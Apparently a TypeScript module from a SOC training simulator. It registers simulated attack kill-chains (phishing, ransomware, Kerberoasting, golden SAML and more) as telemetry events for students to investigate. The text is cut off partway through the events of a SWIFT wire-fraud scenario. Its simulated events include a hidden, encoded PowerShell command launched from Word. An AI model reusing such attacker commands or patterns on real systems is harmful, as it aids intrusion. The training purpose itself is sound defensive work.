/**
 * Attack Story registry - the single source of truth for per-session attack narratives.
 *
 * Each story is a coherent, ordered kill-chain (10 events) built from the
 * scenario telemetry in src/lib/sim/scenarioEvents.ts and the packs'
 * *.events.ts modules. The dashboard picks ONE story per session (per company),
 * injects its events IN ORDER in small phases, and uses the story metadata
 * (title + MITRE techniques) as ground truth for the incident-report grader.
 *
 * This module is loaded IN THE BROWSER (simData.ts), so it must import only the
 * events-only halves, never the scenario builders (scenarios.ts or a pack's own
 * .ts): those carry the answer key, and whatever is imported here ships in a
 * public /_next/static chunk. clientAnswerKeyGuard.test.ts enforces this.
 *
 * Diversity guarantees:
 *  - Company fit: a story is only offered to companies whose SIEM architecture
 *    actually contains the story's log sources (K8s pod escape never appears
 *    at a hospital with no Kubernetes).
 *  - Anti-repeat memory: the last N picked story ids are remembered in
 *    localStorage so consecutive sessions always see different attacks.
 *  - Victim variation: ~50% of sessions swap the victim user for another
 *    employee from the company pool.
 */

import { s1ConfidenceLevel } from "@/lib/edr/s1Verdict";
import {
  phishingToExfilEvents, becScenarioEvents, ransomwareScenarioEvents, oauthScenarioEvents,
  insiderThreatScenarioEvents, impossibleTravelScenarioEvents, cloudKeyLeakS3ExfilScenarioEvents,
  dcSyncScenarioEvents, supplyChainScenarioEvents, mfaFatigueScenarioEvents,
  asRepRoastingScenarioEvents, ntlmRelayScenarioEvents, k8sPodEscapeScenarioEvents,
  oauthConsentPhishingScenarioEvents, kerberoastingScenarioEvents, dnsTunnelingScenarioEvents,
  lolBinsScenarioEvents, phishingMalwareScenarioEvents, usbMalwareScenarioEvents,
  browserExtensionMalwareScenarioEvents, techSupportScamScenarioEvents,
  crackedSoftwareScenarioEvents, maliciousMacroScenarioEvents,
} from "@/lib/sim/scenarioEvents";
// Expert scenario-packs - hand-authored, vendor-accurate kill-chains that until
// now only lived in the static /scenarios exercise and never surfaced in the
// LIVE dashboard feed. Wiring them here roughly doubles the attack variety a
// student can meet live. Each is company-restricted (below) to the estates whose
// telemetry actually carries it - ESXi/vCenter at on-prem datacenters, Linux
// auditd where there are Linux servers, AiTM/AD attacks at the M365/AD shops.
import { esxiRansomwareScenarioEvents }        from "@/lib/sim/scenario-packs/esxiRansomware.events";
import { storyThemes } from "@/lib/team/storyCategory";
import { isNonHumanAccount, isRehomeablePerson } from "@/lib/sim/nonHuman";
import { companyNetbios as companyNetbiosOf, makeCtx } from "@/lib/logs/native/ctx";
import { testNetIp } from "@/lib/logs/native/sources/remote-access-shared";
import { edrFacts, stashThread } from "@/lib/logs/native/sources/edr-normalize";
import { withVendorThreatName } from "@/lib/logs/native/threatNames";
import { threadIdentityContext } from "@/lib/logs/native/sources/_identity-common";
import { threadEndpointStory } from "@/lib/logs/native/sources/_proc-identity";
import { rogueAdminAccountScenarioEvents }     from "@/lib/sim/scenario-packs/rogueAdminAccount.events";
import { impossibleTravelBasicScenarioEvents } from "@/lib/sim/scenario-packs/impossibleTravelBasic.events";
import { webShellRceScenarioEvents }           from "@/lib/sim/scenario-packs/webShellRce.events";
import { linuxSshPersistenceScenarioEvents }   from "@/lib/sim/scenario-packs/linuxSshPersistence.events";
import { aitmTokenTheftScenarioEvents }        from "@/lib/sim/scenario-packs/aitmTokenTheft.events";
import { bruteForceSingleAccountScenarioEvents } from "@/lib/sim/scenario-packs/bruteForceSingleAccount.events";
// Foundation-tier additions. Before these, the easy tier held 7 stories, and
// after company-fit filtering the two Okta-only estates (rocketstack,
// quantumbank) saw just 4 - smaller than the old 8-story anti-repeat window, so the anti-repeat
// filter emptied and easy-mode students met a repeat by their fifth session.
// Three of the five are deliberately source-light (edr + firewall only) so they
// fit every estate; the Okta and Google Workspace packs exist specifically to
// give the two non-Microsoft companies an identity and an email scenario.
import { oktaPasswordBurstScenarioEvents }        from "@/lib/sim/scenario-packs/oktaPasswordBurst.events";
import { fakeBrowserUpdateScenarioEvents }        from "@/lib/sim/scenario-packs/fakeBrowserUpdate.events";
import { trojanizedInstallerKeyloggerScenarioEvents } from "@/lib/sim/scenario-packs/trojanizedInstallerKeylogger.events";
import { gwsPhishingAttachmentScenarioEvents }    from "@/lib/sim/scenario-packs/gwsPhishingAttachment.events";
import { bundledCryptominerScenarioEvents }       from "@/lib/sim/scenario-packs/bundledCryptominer.events";
// Second foundation batch (six more source-light edr+firewall packs). Even after
// the first batch, the easy pool per company sat right at RECENT_N=8, so a
// student who played daily could still meet a repeat within a working week.
// These six lift every company's foundation pool clear of the anti-repeat window
// and add genuinely different initial-access tradecraft (SEO-poisoned installer,
// ISO/MotW smuggling, drive-by miner, ClickFix fake-CAPTCHA, clipboard clipper,
// scheduled-task persistence) so consecutive easy sessions feel distinct.
import { seoPoisonedInstallerScenarioEvents }     from "@/lib/sim/scenario-packs/seoPoisonedInstaller.events";
import { isoContainerSmugglingScenarioEvents }    from "@/lib/sim/scenario-packs/isoContainerSmuggling.events";
import { driveByBrowserMinerScenarioEvents }      from "@/lib/sim/scenario-packs/driveByBrowserMiner.events";
import { clickFixFakeCaptchaScenarioEvents }      from "@/lib/sim/scenario-packs/clickFixFakeCaptcha.events";
import { clipboardClipperScenarioEvents }         from "@/lib/sim/scenario-packs/clipboardClipper.events";
import { scheduledTaskPersistenceScenarioEvents } from "@/lib/sim/scenario-packs/scheduledTaskPersistence.events";
// P0 attack-coverage additions (docs/live-feed-attack-coverage-review.md). These
// close the biggest gaps DBIR/CISA flag versus what the feed taught: infostealer
// cookie theft + session replay (the #1 real credential source), edge-appliance
// pre-auth exploitation (dominant ransomware entry), exfil-only "no-encryptor"
// extortion (modern double-extortion reality), and help-desk MFA-reset account
// takeover (Scattered Spider). They also lift the thin core/advanced pools clear
// of the RECENT_N=8 anti-repeat window for the M365/Okta estates.
import { infostealerSessionTheftScenarioEvents }  from "@/lib/sim/scenario-packs/infostealerSessionTheft.events";
import { edgeVpnCveExploitScenarioEvents }        from "@/lib/sim/scenario-packs/edgeVpnCveExploit.events";
import { exfilFirstExtortionScenarioEvents }      from "@/lib/sim/scenario-packs/exfilFirstExtortion.events";
import { helpdeskMfaResetScenarioEvents }         from "@/lib/sim/scenario-packs/helpdeskMfaReset.events";
import { COMPANY_ATTACKS, COMPANY_EVENTS, ROCKETSTACK_CRED_STUFFING_CHAIN } from "@/lib/sim/companyProfiles";
import { COMPANY_PROFILES, COMPANY_ASSETS, companyHostOs, withHostOs, type HostOs, type SeatRole } from "@/lib/sim/companyProfilesMeta";
import { hostOsFromRows } from "@/lib/sim/hostOs";
import type { AiStoryDef } from "./ai-stories/wave2";
import { varyAttackerInfra, varyAttackerDomains, collectDocIps, attackerDomainsOf } from "@/lib/sim/variation";
import { varyAttackerArtifacts, reencodeCommands, composeSwaps, type ArtifactVariation } from "@/lib/sim/artifactVariation";

/** One render's variation: attacker addresses, registered domains, and the artifact layer's maps. */
export type RenderVariation = { ips: Record<string, string>; domains: Record<string, string> } & Omit<ArtifactVariation, "domains"> & { dga: Record<string, string> };
import { placeRows, setAddressSources } from "@/lib/sim/addressPlaces";
import { companyFeedPool } from "./feedPool";
import { BENIGN_EVENTS } from "./benignEvents";
import { varyRemoteTool } from "@/lib/sim/remoteToolVariation";
import { streamOf } from "@/lib/team/variety";
import { AI_CORE_STORIES } from "./ai-stories/core";
import { AI_EXTRA_STORIES } from "./ai-stories/extra";
import { AI_WAVE2_STORIES } from "./ai-stories/wave2";
import { AI_FOUNDATION_STORIES } from "./ai-stories/foundation";
import { AI_ADVANCED_A_STORIES } from "./ai-stories/advanced-a";
import { AI_WAVE3_A_STORIES } from "./ai-stories/wave3-a";
import { AI_WAVE3_B_STORIES } from "./ai-stories/wave3-b";
import { AI_WAVE3_C_STORIES } from "./ai-stories/wave3-c";
import { AI_WAVE3_D_STORIES } from "./ai-stories/wave3-d";
import { AI_WAVE4_A_STORIES } from "./ai-stories/wave4-a";
import { AI_WAVE4_B_STORIES } from "./ai-stories/wave4-b";
import { AI_ROUND5_STORIES } from "./ai-stories/round5";
import { CLOUD_ROUND6_STORIES } from "./cloud-stories/round6";
import { CLOUD_ROUND7_AZURE } from "./cloud-stories/round7-azure";
import { CLOUD_ROUND7_K8S } from "./cloud-stories/round7-k8s";
import { CLOUD_ROUND7_GCP } from "./cloud-stories/round7-gcp";
import { AI_ROUND7_STORIES } from "./ai-stories/round7-ai";
import { CLOUD_ROUND7_STORIES } from "./cloud-stories/round7";
import { SOLO_ROUND8_STORIES } from "./solo-round8";
import { SOLO_POOLS_STORIES } from "./solo-pools";
import { BEC_AP_VENDOR_BANK_CHANGE } from "./team-round9/bec-ap-vendor-bank-change";
import { ROUND9_CLICKFIX_STORIES } from "./round9/clickfix-infostealer";
import { NET_C2_BEACON_STORIES } from "./net-stories/c2-beacon";
import { TEAM_R9_INSIDER_LEAVER } from "./team-round9/insider-leaver";
import { NET_C2_DGA_STORIES } from "./net-stories/net-c2-dga";
import { NET_C2_TUNNEL_STORIES } from "./net-stories/net-c2-tunnel";
import { CORE_STORIES } from "./core-stories";
import { aiLlmJackingScenarioEvents } from "@/lib/sim/scenario-packs/aiLlmJacking.events";
import { WEB_ENTRY_STORIES } from "./web-stories/entry";
import { WEB_ADVANCED_STORIES } from "./web-stories/advanced";
import { WEB_INJECTION_STORIES } from "./web-stories/injection";
import { POOL_DOC_IPS } from "@/lib/sim/poolDocIps";
import { lateralMovementPthScenarioEvents }        from "@/lib/sim/scenario-packs/lateralMovementPth.events";
import { goldenSamlScenarioEvents }                from "@/lib/sim/scenario-packs/goldenSaml.events";
import { windowsPrivescTokenScenarioEvents }       from "@/lib/sim/scenario-packs/windowsPrivescToken.events";
import { linuxPrivescSuidScenarioEvents }          from "@/lib/sim/scenario-packs/linuxPrivescSuid.events";
import { azureManagedIdentityAbuseScenarioEvents } from "@/lib/sim/scenario-packs/azureManagedIdentityAbuse.events";
import { gcpSaKeyTheftScenarioEvents }             from "@/lib/sim/scenario-packs/gcpSaKeyTheft.events";
import type { TelemetryEvent } from "@/lib/sim/types";
import { ecsTechnique } from "@/lib/logs/ecsFields";
import { isPeerAddressedRecord } from "@/lib/sim/peerRecords";
import { attackName } from "./attackNames";
import { withAuthBurst } from "./authBursts";
import { scriptCommands } from "@/lib/sim/scriptCommands";

/**
 * Real difficulty for STORY SELECTION - how simple the attack itself is for a
 * student who is brand-new to SOC work, not how "advanced" the technique
 * sounds. This is independent of scenarios.ts's own `difficulty` field, which
 * grades attacker sophistication and was found (2026-07-03 alignment audit)
 * to mislabel several multi-stage identity attacks as "beginner."
 *  - foundation: one host, one user, no lateral movement, no credential
 *    theft, no cloud pivot. Safe as literally the first attack ever seen.
 *  - core: contained to one system/domain but multi-stage, or requires
 *    reading more than one log source together.
 *  - advanced: full kill chain - lateral movement, credential theft, cloud
 *    pivot, or multi-host/multi-domain reasoning.
 */
export type StoryComplexity = "foundation" | "core" | "advanced";

export interface AttackStory {
  id: string;
  title: string;
  events: TelemetryEvent[];
  /** Unique MITRE technique ids across the story's events - report ground truth */
  mitre: string[];
  /** Explicit company allowlist. Omitted = decided by the source-fit rule. */
  companies?: string[];
  /**
   * Which engine deals it. The single-player dashboard and Team Training never share a story (Tal, 2026-11-12:
   * "different data, different stories"): true = Team Training only, absent = the single-player dashboard only.
   */
  teamOnly?: boolean;
  /** The single-player dashboard keeps this company lock when Team Training no longer has one. */
  soloCompanies?: string[];
  /** The job the story's main person must hold: instantiateStory draws them, and their machine, from the company's seats. */
  seat?: SeatRole;
  /** The story brings its own servers (an AI worker, a build agent): they keep their authored name under the company's prefix, never landing on a DC, file server, backup, PACS or SQL host. */
  ownServers?: boolean;
  /** The authored office egress: it and its place become the company's own, so a cloud record and the EDR's external address agree. */
  officeEgress?: string;
  /**
   * A host name of an AWS regional endpoint that a row of another product names (a firewall's URL record of
   * sts.us-east-1.amazonaws.com) is written for us-east-1 and becomes the endpoint of the company's home Region,
   * the Region its CloudTrail records of the same call carry.
   */
  awsHomeRegionHosts?: boolean;
  /**
   * Variants of one parametric template (a different app, entry point, pretext and look-alike for the same attack):
   * the picker draws the family first, then one variant, so a template with three variants is dealt as often as a
   * single story, and a variant counts as "seen" once any of its family was.
   */
  family?: string;
  /**
   * EDR products (native source ids) that keep no record of one of the story's key steps, so the step would be
   * invisible on a session running one: Team Training never deals the story there (teamStoryFilter), whatever
   * company or organization it is re-homed onto. Our Sophos renderer, for one, has no file-read record.
   */
  notOnEdr?: string[];
  complexity: StoryComplexity;
}

// ── Scenario bundles (instantiated once at module load) ───────────────────────

const _phishing         = phishingToExfilEvents();
const _bec              = becScenarioEvents();
const _ransomware       = ransomwareScenarioEvents();
const _oauth            = oauthScenarioEvents();
const _insider          = insiderThreatScenarioEvents();
const _impossibleTravel = impossibleTravelScenarioEvents();
const _awsKeyLeak       = cloudKeyLeakS3ExfilScenarioEvents();
const _dcsync           = dcSyncScenarioEvents();
const _supplyChain      = supplyChainScenarioEvents();
const _mfaFatigue       = mfaFatigueScenarioEvents();
const _asrepRoasting    = asRepRoastingScenarioEvents();
const _ntlmRelay        = ntlmRelayScenarioEvents();
const _k8sPodEscape     = k8sPodEscapeScenarioEvents();
const _oauthConsent     = oauthConsentPhishingScenarioEvents();
const _kerberoasting    = kerberoastingScenarioEvents();
const _dnsTunneling     = dnsTunnelingScenarioEvents();
const _lolbins          = lolBinsScenarioEvents();
const _phishingMalware  = phishingMalwareScenarioEvents();
const _usbMalware       = usbMalwareScenarioEvents();
const _browserExtension = browserExtensionMalwareScenarioEvents();
const _techSupportScam  = techSupportScamScenarioEvents();
const _crackedSoftware  = crackedSoftwareScenarioEvents();
const _maliciousMacro   = maliciousMacroScenarioEvents();

// Expert scenario-packs (see import note above)
const _esxiRansomware   = esxiRansomwareScenarioEvents();
const _rogueAdmin       = rogueAdminAccountScenarioEvents();
const _impossibleTravelBasic = impossibleTravelBasicScenarioEvents();
const _webShellRce      = webShellRceScenarioEvents();
const _linuxSshPersistence = linuxSshPersistenceScenarioEvents();
const _aitmTokenTheft   = aitmTokenTheftScenarioEvents();
const _bruteForceSingle = bruteForceSingleAccountScenarioEvents();
const _oktaPasswordBurst    = oktaPasswordBurstScenarioEvents();
const _fakeBrowserUpdate    = fakeBrowserUpdateScenarioEvents();
const _trojanizedKeylogger  = trojanizedInstallerKeyloggerScenarioEvents();
const _gwsPhishAttachment   = gwsPhishingAttachmentScenarioEvents();
const _bundledCryptominer   = bundledCryptominerScenarioEvents();
const _seoPoisonedInstaller    = seoPoisonedInstallerScenarioEvents();
const _isoContainerSmuggling   = isoContainerSmugglingScenarioEvents();
const _driveByBrowserMiner     = driveByBrowserMinerScenarioEvents();
const _clickFixFakeCaptcha     = clickFixFakeCaptchaScenarioEvents();
const _clipboardClipper        = clipboardClipperScenarioEvents();
const _scheduledTaskPersistence = scheduledTaskPersistenceScenarioEvents();
// P0 additions (see import note above)
const _infostealerSessionTheft = infostealerSessionTheftScenarioEvents();
const _edgeVpnCveExploit        = edgeVpnCveExploitScenarioEvents();
const _exfilFirstExtortion      = exfilFirstExtortionScenarioEvents();
const _helpdeskMfaReset         = helpdeskMfaResetScenarioEvents();
const _lateralMovementPth       = lateralMovementPthScenarioEvents();
const _goldenSaml               = goldenSamlScenarioEvents();
const _windowsPrivescToken      = windowsPrivescTokenScenarioEvents();
const _linuxPrivescSuid         = linuxPrivescSuidScenarioEvents();
const _azureManagedIdentityAbuse = azureManagedIdentityAbuseScenarioEvents();
const _gcpSaKeyTheft            = gcpSaKeyTheftScenarioEvents();

const deriveMitre = (events: TelemetryEvent[]): string[] =>
  Array.from(new Set(events.map(e => e.mitre_technique).filter(Boolean))) as string[];

const story = (
  id: string,
  bundle: { title: string; events: TelemetryEvent[] },
  complexity: StoryComplexity,
  companies?: string[],
  opts: { officeEgress?: string } = {},
): AttackStory => ({
  id,
  // The instructor picks and debriefs attacks by name; the scenario's own title is a neutral ticket line.
  title: attackName(bundle.title),
  // Stamp each event with the story's tier so enrichEvent can scale log fidelity
  // (clean for foundation, production-grade noise for advanced).
  events: bundle.events.map(e => ({ ...e, tier: e.tier ?? complexity })),
  mitre: deriveMitre(bundle.events),
  complexity,
  ...(companies ? { companies } : {}),
  ...(opts.officeEgress ? { officeEgress: opts.officeEgress } : {}),
});

const GENERIC_STORIES: AttackStory[] = [
  // ── foundation: one host, one user, no lateral movement - safe as a first attack ──
  story("phishing-malware",     _phishingMalware,     "foundation"),
  story("usb-malware",          _usbMalware,          "foundation"),
  story("browser-extension",    _browserExtension,    "foundation"),
  story("tech-support-scam",    _techSupportScam,     "foundation"),
  story("cracked-software",     _crackedSoftware,     "foundation"),
  story("malicious-macro",      _maliciousMacro,      "foundation"),

  // ── core: contained but multi-stage, or needs more than one log source read together ──
  story("insider",          _insider,          "core"),
  // One attack in two tellings: the draw treats them as one family, so a shift never deals both.
  { ...story("impossible-travel", _impossibleTravel, "core"), family: "impossible-travel" },

  // ── advanced: full kill chain - lateral movement, credential theft, cloud pivot, or
  // multi-account/multi-domain reasoning. Mislabeled "beginner" by scenarios.ts's own
  // difficulty field for bec/mfa-fatigue (attacker-sophistication axis, not
  // student-readiness) - reclassified here per the 2026-07-03 alignment audit.
  story("phishing",          _phishing,        "advanced"),
  story("bec",               _bec,             "advanced"),
  story("ransomware",        _ransomware,      "advanced"),
  story("oauth",             _oauth,           "advanced"),
  // AWS-native (GitHub secret leak → S3 exfil) - rocketstack is the cloud-native
  // estate whose identities these carry; keeps the feed tenant-pure.
  story("aws-key-leak-s3-exfil", _awsKeyLeak,   "advanced", ["rocketstack"]),
  story("dcsync",            _dcsync,          "advanced"),
  story("supply-chain",      _supplyChain,     "advanced", ["rocketstack"]),
  story("mfa-fatigue",       _mfaFatigue,      "advanced"),
  story("asrep-roasting",    _asrepRoasting,   "advanced"),
  story("ntlm-relay",        _ntlmRelay,       "advanced"),
  // Kubernetes attack only makes sense at the cloud-native SaaS company
  story("k8s-pod-escape",    _k8sPodEscape,    "advanced", ["rocketstack"]),
  story("oauth-consent",     _oauthConsent,    "advanced"),
  story("kerberoasting",     _kerberoasting,   "advanced"),
  story("dns-tunneling",     _dnsTunneling,    "advanced"),
  story("lolbins",           _lolbins,         "advanced"),

  // ── Expert scenario-packs, now live in the dashboard feed ──────────────────
  // Company-restricted to the estates whose telemetry actually carries the
  // attack (these packs use windows_security / linux_audit / waf / db_monitor /
  // email_gateway sources that the source-fit heuristic can't map, so an
  // explicit allowlist is required - same mechanism as k8s-pod-escape).

  // Single-account brute force, visible entirely in Windows auth logs - one
  // user, one source, no lateral movement: a genuine foundation-tier attack
  // that finally gives the Easy tier an identity scenario (was malware-only).
  story("bruteforce-single", _bruteForceSingle,      "foundation", ["nexacorp", "medcore", "globallogis"]),

  // The same lesson for estates with no Active Directory - the whole attack
  // lives in the Okta System Log. Deliberately ends in FAILURE at the second
  // factor: the password is compromised even though nobody got in.
  story("okta-password-burst", _oktaPasswordBurst,   "foundation", ["rocketstack", "quantumbank"]),

  // Google Workspace email-borne foundation story. rocketstack is the only
  // estate that ships gws telemetry, and until now it had no email scenario at
  // the easy tier at all.
  story("gws-phish-attachment", _gwsPhishAttachment, "foundation", ["rocketstack"]),

  // Source-light on purpose (edr + firewall), so every company can draw them.
  story("fake-browser-update", _fakeBrowserUpdate,   "foundation"),
  story("trojanized-keylogger", _trojanizedKeylogger, "foundation"),
  story("bundled-cryptominer", _bundledCryptominer,  "foundation"),
  // Second foundation batch - source-light (edr+firewall), fits every company.
  story("seo-poisoned-installer",  _seoPoisonedInstaller,    "foundation"),
  story("iso-container-smuggling", _isoContainerSmuggling,   "foundation"),
  story("drive-by-browser-miner",  _driveByBrowserMiner,     "foundation"),
  story("clickfix-fake-captcha",   _clickFixFakeCaptcha,     "foundation"),
  story("clipboard-clipper",       _clipboardClipper,        "foundation"),
  story("scheduled-task-persistence", _scheduledTaskPersistence, "foundation"),

  // core - contained identity/AD attacks that need correlating a few events
  { ...story("impossible-travel-basic", _impossibleTravelBasic, "core", ["nexacorp", "medcore", "globallogis", "quantumbank"]), family: "impossible-travel" },
  story("rogue-admin",       _rogueAdmin,            "core", ["nexacorp", "medcore", "globallogis"]),

  // advanced - full kill chains on infrastructure the on-prem/cloud estates run
  story("esxi-ransomware",   _esxiRansomware,        "advanced", ["medcore", "globallogis", "nexacorp"]),
  story("webshell-rce",      _webShellRce,           "advanced", ["rocketstack", "quantumbank", "nexacorp"]),
  story("linux-ssh-persistence", _linuxSshPersistence, "advanced", ["globallogis", "rocketstack"]),
  story("aitm-token-theft",  _aitmTokenTheft,        "advanced", ["nexacorp", "medcore", "globallogis"]),

  // ── P0 attack-coverage additions (docs/live-feed-attack-coverage-review.md) ──
  // Grouped by tier. All four are Entra/M365-native except edge-vpn, which is a
  // source-light appliance→internal-host chain that fits every estate.

  // core - infostealer cookie theft then session replay bypassing MFA (the #1
  // real-world credential source). Needs Entra sign-in logs to show the replay,
  // so it is offered to the three M365 estates only.
  story("infostealer-session-theft", _infostealerSessionTheft, "core", ["nexacorp", "medcore", "globallogis"]),

  // core - help-desk social engineering → MFA reset → new-device logon
  // (Scattered Spider). ServiceNow ticket + Entra auth/audit, M365 estates only.
  story("helpdesk-mfa-reset", _helpdeskMfaReset,     "core", ["nexacorp", "medcore", "globallogis"]),

  // advanced - pre-auth exploitation of an internet-facing SSL-VPN appliance as
  // initial access, then a pivot to an internal Windows host. Source-light
  // (firewall/vpn + edr + siem), so every company can draw it.
  story("edge-vpn-cve-exploit", _edgeVpnCveExploit,  "advanced"),

  // advanced - exfil-only "no-encryptor" double extortion: mass staging →
  // archive → cloud egress with T1486 deliberately absent. Needs a DLP surface
  // (Purview), so it is offered to the three M365 estates.
  story("exfil-first-extortion", _exfilFirstExtortion, "advanced", ["nexacorp", "medcore", "globallogis"]),

  // ── Classic, well-documented techniques promoted from the /scenarios packs ──
  // Each leaves a textbook log trail a student can learn to read.

  // core - single-host privilege escalation: SeImpersonatePrivilege + named-pipe
  // token impersonation on an IIS host (Windows Security, Sysmon, MDE).
  story("windows-privesc-token", _windowsPrivescToken, "core", ["nexacorp", "medcore", "globallogis"]),
  // core - the Linux twin: a misconfigured SUID binary turns a foothold into root
  // (auditd execve with euid=0, CrowdStrike). Linux estates only.
  story("linux-privesc-suid", _linuxPrivescSuid, "core", ["globallogis", "rocketstack"]),
  // advanced - Pass-the-Hash: NTLM network logons (4624 type 3) with no matching
  // interactive logon, a service install on the file server, then a second hop to the DC.
  story("lateral-movement-pth", _lateralMovementPth, "advanced", ["nexacorp", "medcore", "globallogis"]),
  // advanced - Golden SAML: federated sign-ins for admins with no matching AD FS
  // token issuance (Event 1200), after the signing key was read on the AD FS server.
  // The pack's corporate egress (the office the benign AD FS sign-ins come from) is each company's own office.
  story("golden-saml", _goldenSaml, "advanced", ["nexacorp", "medcore", "globallogis"], { officeEgress: "203.0.113.85" }),
  // advanced - a client secret quietly added to an existing app registration, then
  // used from outside: service-principal sign-ins whose credential key id matches the
  // added secret, a self-granted role, Key Vault and Storage key reads. The two Azure estates.
  story("azure-managed-identity-abuse", _azureManagedIdentityAbuse, "advanced", ["nexacorp", "medcore"]),
  // advanced - a phished developer login mints a user-managed key on an over-permissioned
  // service account, then drives it from outside: CreateServiceAccountKey in the Admin
  // Activity log, then Data Access reads whose serviceAccountKeyName is that key. Two real
  // (Low) Event Threat Detection findings. RocketStack runs its data platform on GCP.
  story("gcp-sa-key-theft", _gcpSaKeyTheft, "advanced", ["rocketstack"]),
];

// ── Company-specific chains ────────────────────────────────────────────────────
// COMPANY_ATTACKS holds 4 hand-authored, vendor-accurate kill-chains per company
// (16 events each = 4 chains x 4 events), written specifically against that
// company's real security stack. These were orphaned by the old attack-pool
// mechanism and are now promoted into proper AttackStory entries so every
// company gets meaningfully more story variety instead of leaning on the
// generic cross-company pool above.
const CHAIN_TITLES: Record<string, string[]> = {
  nexacorp: [
    "Phishing → Inbox Rule → Key Vault Secrets Exfil",
    "CEO Account Takeover - Business Email Compromise",
    "Insider Data Theft - Deal Models to Personal Email",
    "AD Password Spray from TOR Exit Node",
  ],
  medcore: [
    "Ransomware - Phishing DOCM to EMR Encryption",
    "Insider Data Theft - Patient Records via USB",
    "VPN Compromise → PACS Medical Imaging Exfil",
    "Cisco VPN Brute Force → Clinical Account Compromise",
  ],
  globallogis: [
    "Finance Phishing → WMS Server Compromise → FTP Exfil",
    "Warehouse Terminal Malware → ERP Lateral Movement",
    "Disgruntled Employee - Bulk Customer Database Theft",
    "SSH Brute Force → Linux Server Root Compromise",
  ],
  rocketstack: [
    "Compromised Okta (TOR) → S3 Customer Database Exfil",
    "Malicious npm Package → Reverse Shell on Dev Workstation",
    "Container Escape → Crypto Mining + Prod Secrets",
    "Okta Credential Stuffing → AWS Console Compromise",
  ],
  quantumbank: [
    "Outlook Dropper → Cobalt Strike → MFA Fatigue → Core Banking Token",
    "CyberArk Vault Abuse - Unauthorized Privilege Escalation",
    "Rogue Trading - Market Manipulation via Authorized Account",
    "SWIFT Password Spray → Core Banking Session Hijack",
  ],
};

/**
 * A company's kill chains, by the chain letter in the event id (nx_a1… → chain a, qb_d3 → chain d),
 * so a chain can carry as many steps as its investigation needs. Ids without a letter fall back
 * to the old fixed slices of four.
 */
function chunk4(events: TelemetryEvent[]): TelemetryEvent[][] {
  const byLetter = new Map<string, TelemetryEvent[]>();
  const loose: TelemetryEvent[] = [];
  for (const e of events) {
    const m = /_([a-z])\d+[a-z]?$/.exec(String(e.id ?? ""));
    if (m) (byLetter.get(m[1]) ?? byLetter.set(m[1], []).get(m[1])!).push(e); else loose.push(e);
  }
  if (loose.length === 0 && byLetter.size > 0) return [...byLetter.keys()].sort().map(k => byLetter.get(k)!);
  const out: TelemetryEvent[][] = [];
  for (let i = 0; i < events.length; i += 4) out.push(events.slice(i, i + 4));
  return out;
}

// These are 4-event slices carved out of larger 16-event company kill chains
// (see chunk4 above) - not individually verified for beginner-friendliness,
// so they default to "core" rather than being assumed simple. They still
// give Medium/Hard sessions company-flavored variety beyond the generic pool.
//
// Exception: a few chain-D slices end in host-to-host lateral movement or a
// root/privilege compromise (medcore-chain-d = VPN brute -> RDP lateral;
// globallogis-chain-d = SSH brute -> root -> dropper). Those meet the "advanced"
// bar, so a Medium session (foundation+core only) must NOT be served them -
// they are promoted to "advanced" and surface at Hard, where they also add
// company-specific variety to the otherwise generic advanced pool.
const ADVANCED_CHAIN_SLICES = new Set(["medcore-chain-d", "globallogis-chain-d"]);
const COMPANY_CHAIN_STORIES: AttackStory[] = Object.entries(COMPANY_ATTACKS).flatMap(
  ([companyId, events]) => {
    const titles = CHAIN_TITLES[companyId] ?? [];
    return chunk4(events).map((chainEvents, i) => {
      const id = `${companyId}-chain-${String.fromCharCode(97 + i)}`;
      return story(id,
        { title: titles[i] ?? `${companyId} - Chain ${String.fromCharCode(65 + i)}`, events: chainEvents },
        ADVANCED_CHAIN_SLICES.has(id) ? "advanced" : "core",
        [companyId]);
    });
  }
);

const ROCKETSTACK_CRED_STUFFING_STORY = story(
  "rocketstack-cred-stuffing",
  { title: "Credential Stuffing → Device Persistence → AWS/GitHub Theft", events: ROCKETSTACK_CRED_STUFFING_CHAIN },
  "advanced",
  ["rocketstack"]
);

// ── Hard-tier content-gap fill (2026-09 content audit) ─────────────────────────
// QuantumBank had only 4 advanced-fit stories before this batch, RocketStack 8 -
// both under/at the RECENT_N=8 anti-repeat window, so a Hard-difficulty class at
// either estate saw the same handful of incidents on repeat. Three hand-authored
// banking/fraud kill-chains for QuantumBank (SWIFT wire-fraud, fraud-monitoring
// tampering, CyberArk PAM abuse -> money-mule payout) and three cloud/devops
// kill-chains for RocketStack (CI/CD pipeline poisoning, Terraform IaC backdoor,
// SaaS OAuth consent-chaining). Each is explicitly company-restricted (same
// mechanism as k8s-pod-escape / esxi-ransomware above) so it bypasses the
// source-fit heuristic and is never offered to a company whose SIEM doesn't
// carry that vendor. Every raw field uses only that vendor's real schema
// (CyberArk PAM, Okta, AWS CloudTrail/GuardDuty, Zscaler ZIA, Palo Alto NGFW,
// CrowdStrike Falcon, GitHub Audit Log, Google Workspace, FortiGate).

// ── QuantumBank Chain E - SWIFT wire-fraud via vendor payment redirect ─────────
const QB_SWIFT_WIRE_FRAUD: TelemetryEvent[] = [
  {
    id: "qbwf1", ts: "2026-06-15T07:50:00.000Z", source: "edr", event_type: "process_create",
    severity: "medium", vendor: "CrowdStrike Falcon Elite", hostname: "WKS-QB-055", user_email: "p.meier@quantumbank.ch", src_ip: "10.100.1.55",
    description: "WINWORD.EXE on WKS-QB-055 spawned a hidden, encoded PowerShell command after p.meier opened Treasury_Counterparty_Update.xlsm",
    mitre_technique: "T1204.002", mitre_tactic: "Execution",
    process: { name: "powershell.exe", pid: 4471, parent_name: "WINWORD.EXE", parent_pid: 3391, user: "p.meier",
               cmdline: "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand JABXAGUAYgBDAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0AA==",
               hash: { sha256: "8e403075db91e11c687fdffe710359d0e04e989f53ac9ac8d005d08130cc23c2" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.CommandLine": "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand JABXAGUAYgBDAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0AA==", "crowdstrike.FileName": "powershell.exe", "crowdstrike.FilePath": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\", "crowdstrike.ParentBaseFileName": "WINWORD.EXE", "crowdstrike.UserName": "p.meier", "crowdstrike.SeverityName": "MEDIUM", "action_result": "allowed" }
  },
  {
    id: "qbwf2", ts: "2026-06-15T07:52:00.000Z", source: "firewall", event_type: "net_connection",
